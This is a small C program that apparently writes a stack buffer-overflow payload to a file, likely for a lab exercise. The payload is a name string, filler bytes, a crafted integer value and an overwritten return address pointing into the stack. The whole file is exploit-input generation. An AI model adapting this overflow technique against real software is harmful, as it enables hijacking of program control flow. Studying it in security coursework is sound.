#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(){
	char buf[80];int i=0;
	FILE *f=fopen("data9","w");
buf[i]='A';i++;buf[i]='G';i++;buf[i]='G';i++;buf[i]='E';i++;
buf[i]='L';i++;buf[i]='O';i++;buf[i]='S';i++;
buf[i]='S';i++;buf[i]='A';i++;buf[i]='L';i++;buf[i]='L';i++;buf[i]='O';i++;
buf[i]='U';i++;buf[i]='F';i++;buf[i]='I';i++;buf[i]='\0';i++;
	for(i=16;i<40;i++)buf[i]='A';
	buf[40]='\xBB';
	buf[41]='\x09';
	buf[42]='\x00';
	buf[43]='\x00';
	buf[44]='\x00';
	for(i=45;i<56;i++)buf[i]='B'; /*-4*/
	buf[i]=(char)0xf0;i++;buf[i]=(char)0xfa;i++;buf[i]=(char)0xff;i++;buf[i]=(char)0xbf;i++; /*ra for below 1st for loop*/
        buf[i]=(char)0xb7;i++;buf[i]=(char)0x01;i++;buf[i]=(char)0x00;i++;buf[i]=(char)0x00;     
        fwrite(buf,sizeof(char),64,f);
	fclose(f);
	return 0;
}	
		
		
		
